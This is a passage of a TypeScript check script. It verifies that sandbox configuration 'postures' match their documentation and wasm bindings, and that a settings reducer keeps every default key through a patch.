    const row = `| \`${entry.id}\` | ${entry.summary} |`;
    if (!docs.includes(row)) {
      fail(`postures: docs/getting-started.md is missing the table row for ${entry.id}:\n  ${row}`);
    }
    const wasm = wasmPostures[i];
    if (
      wasm.id !== entry.id ||
      wasm.title !== entry.title ||
      wasm.label !== entry.label ||
      wasm.summary !== entry.summary ||
      JSON.stringify(wasm.aliases) !== JSON.stringify(entry.aliases)
    ) {
      fail(`postures: wasm entry ${entry.id} drifted from profiles/postures.toml`);
    }
    if (entry.overlay) {
      const merged = apply_posture(baseToml, entry.id);
      const report = validate_toml(merged) as { valid: boolean; errors: Array<{ message: string }> };
      if (!report.valid) {
        fail(
          `postures: overlay ${entry.id} produces an invalid config: ${report.errors.map((e) => e.message).join("; ")}`,
        );
      }
      const patch = tomlToPatch(parseTomlText(merged) as Record<string, any>);
      if (patch.activePreset !== "custom") fail(`postures: ${entry.id} merge did not mark the config custom`);
      if (entry.id === "isolated" && patch.intWayland !== false) fail("postures: isolated must turn wayland off");
      if (entry.id === "desktop" && patch.intWayland !== true) fail("postures: desktop must turn wayland on");
      if (entry.id === "dev" && (patch.intWayland !== true || patch.hostExecEnabled !== true)) {
        fail("postures: dev must enable wayland and host-exec");
      }
    } else if (apply_posture(baseToml, entry.id) !== baseToml) {
      fail(`postures: ${entry.id} must be a no-op`);
    }
  }
  console.log(
    `✓ postures: ${manifest.posture.length} postures match docs and apply through the wizard merge`,
  );
}

// Every key in the schema defaults must survive a patch through the
// reducer: this is the guard that catches a repeat of the 19
// silently-dropped fields (presets, Reset, import, share links and session
// restore all funnel through `applyPatch`).
{
  const keys = Object.keys(initialStudioValues());
  const failedKeys: string[] = [];
  for (const key of keys) {
    const sentinel = { __sentinel: key };
    const next = studioReducer(defaults, {
      type: "patch",
      patch: { [key]: sentinel },
    }) as unknown as Record<string, unknown>;
    if (next[key] !== sentinel) failedKeys.push(key);
  }
  // Unknown keys are ignored, not stored.
  const withUnknown = studioReducer(defaults, {
    type: "patch",
    patch: { __no_such_key: 1 },
  }) as unknown as Record<string, unknown>;
  if (failedKeys.length > 0) {
    console.error(`✗ reducer-keys: patch dropped ${failedKeys.length} key(s): ${failedKeys.join(", ")}`);
    process.exit(1);
  }
  if ("__no_such_key" in withUnknown) {
    console.error("✗ reducer-keys: unknown patch key was stored");
    process.exit(1);
  }
  console.log(`✓ reducer-keys: all ${keys.length} defaults survive applyPatch`);
}
